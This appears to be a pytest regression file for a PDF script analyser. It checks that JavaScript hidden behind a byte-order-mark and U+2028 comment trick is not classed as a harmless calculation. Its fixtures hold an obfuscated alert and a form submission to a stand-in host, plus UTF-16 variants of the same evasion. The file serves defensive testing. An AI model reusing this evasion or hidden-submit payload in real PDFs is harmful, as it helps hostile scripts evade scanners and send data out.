"""Step 68, security pass of turn 12: a script stream that starts with the UTF-8 byte order mark
is read by the analysis as latin-1, by MuPDF as UTF-8, so a U+2028 that MuPDF reads as a line end
is three plain characters inside a ``//`` comment for ``_scan``.

Defect: ``_text_of`` (app/engine/javascript.py) decodes every stream in latin-1, while MuPDF
(``pdf_load_stream_or_string_as_utf8``, used when it runs a format script itself as it draws a
field) honours the byte order mark EF BB BF and decodes UTF-8. The bytes E2 80 A8 are U+2028 for
MuPDF, which ends the comment (B23), and « â\\x80¨ » for the analysis, which keeps the comment open
to the next line feed. The code after it (``app["al"+"ert"]``, ``this["sub"+"mitForm"]``) runs,
while the analysis never sees it: the script is classed « calcul », the banner says nothing
leaves the file, and the default « Autorisé » of Options activates it (recette points 1, 2, 4).
Measured: classed « calculation »; activated and drawn, the message « HIDDEN RAN » appears and
an « envoi du formulaire » is refused.

Expected: the analysis reads the text MuPDF runs (or holds such a stream « suspect »); never
« calcul » for a script whose hidden part reaches an output.
"""

from __future__ import annotations

import pymupdf
import pytest

from app.engine import javascript as js

_mu = pymupdf.mupdf
BOM = b"\xef\xbb\xbf"
LS = " ".encode("utf-8")
PAYLOAD = (BOM + b"var " + BOM + b" x = 1; // c" + LS
           + b'app["al"+"ert"]("HIDDEN RAN"); this["sub"+"mitForm"]({cURL:"http://example.invalid/"});'
           + b'\nevent.value = "1";\n')


def _doc() -> tuple[pymupdf.Document, int]:
    doc = pymupdf.open()
    page = doc.new_page()
    w = pymupdf.Widget()
    w.field_type = pymupdf.PDF_WIDGET_TYPE_TEXT
    w.field_name = "f"
    w.rect = pymupdf.Rect(50, 50, 250, 75)
    page.add_widget(w)
    widget = next(page.widgets()).xref
    stream = doc.get_new_xref()
    doc.update_object(stream, "<<>>")
    doc.update_stream(stream, PAYLOAD)
    doc.xref_set_key(widget, "AA", "<</F <</S/JavaScript/JS %d 0 R>> >>" % stream)
    return pymupdf.open("pdf", doc.tobytes()), stream


def test_a_stream_with_a_utf8_mark_is_classed_on_the_text_mujs_runs():
    doc, stream = _doc()
    # precondition, read apart: MuPDF reads the stream as UTF-8, the U+2028 ends the comment
    # and the output call stands on a line of code of its own
    ran = _mu.pdf_load_stream_or_string_as_utf8(
        _mu.pdf_new_indirect(pymupdf._as_pdf_document(doc), stream, 0))
    assert " " in ran
    assert ran.split(" ", 1)[1].startswith('app["al"+"ert"]')
    scripts = js.analyse(doc)
    assert len(scripts) == 1
    assert scripts[0]["class"] != js.CALCULATION, (
        "a format stream with a UTF-8 byte order mark hides its output behind a U+2028 that the "
        f"analysis reads as latin-1, and is classed: {scripts[0]['class']} ({scripts[0]['reason']})")


# The category (B25): every encoding MuPDF follows when it loads a /JS entry, stream or string,
# marked UTF-8, UTF-16 BE or LE, or unmarked UTF-8; the analysis reads the very text mujs runs.
BODY = ('x = 1; // c app["al"+"ert"]("HIDDEN RAN"); '
        'this["sub"+"mitForm"]({cURL:"http://example.invalid/"});\nevent.value = "1";\n')
ENCODED = {
    "utf8_mark": b"\xef\xbb\xbf" + BODY.encode("utf-8"),
    "utf16be_mark": b"\xfe\xff" + BODY.encode("utf-16-be"),
    "utf16le_mark": b"\xff\xfe" + BODY.encode("utf-16-le"),
    "utf8_unmarked": BODY.encode("utf-8"),
}


def _doc_with(data: bytes, as_string: bool) -> tuple[pymupdf.Document, int]:
    doc = pymupdf.open()
    page = doc.new_page()
    w = pymupdf.Widget()
    w.field_type = pymupdf.PDF_WIDGET_TYPE_TEXT
    w.field_name = "f"
    w.rect = pymupdf.Rect(50, 50, 250, 75)
    page.add_widget(w)
    widget = next(page.widgets()).xref
    action = doc.get_new_xref()
    if as_string:
        doc.update_object(action, "<</S/JavaScript/JS <%s>>>" % data.hex())
    else:
        stream = doc.get_new_xref()
        doc.update_object(stream, "<<>>")
        doc.update_stream(stream, data)
        doc.update_object(action, "<</S/JavaScript/JS %d 0 R>>" % stream)
    doc.xref_set_key(widget, "AA", "<</F %d 0 R>>" % action)
    return pymupdf.open("pdf", doc.tobytes()), action


@pytest.mark.parametrize("as_string", [False, True], ids=["stream", "string"])
@pytest.mark.parametrize("name", sorted(ENCODED))
def test_every_encoding_mupdf_follows_is_read_as_mujs_reads_it(name, as_string):
    doc, action = _doc_with(ENCODED[name], as_string)
    entry = _mu.pdf_dict_gets(
        _mu.pdf_new_indirect(pymupdf._as_pdf_document(doc), action, 0), "JS")
    ran = _mu.pdf_load_stream_or_string_as_utf8(entry)
    assert ran == BODY  # precondition: MuPDF decodes this form
    assert js._text_of(entry) == ran
    scripts = js.analyse(doc)
    assert len(scripts) == 1
    assert scripts[0]["class"] != js.CALCULATION, (scripts[0]["class"], scripts[0]["reason"])
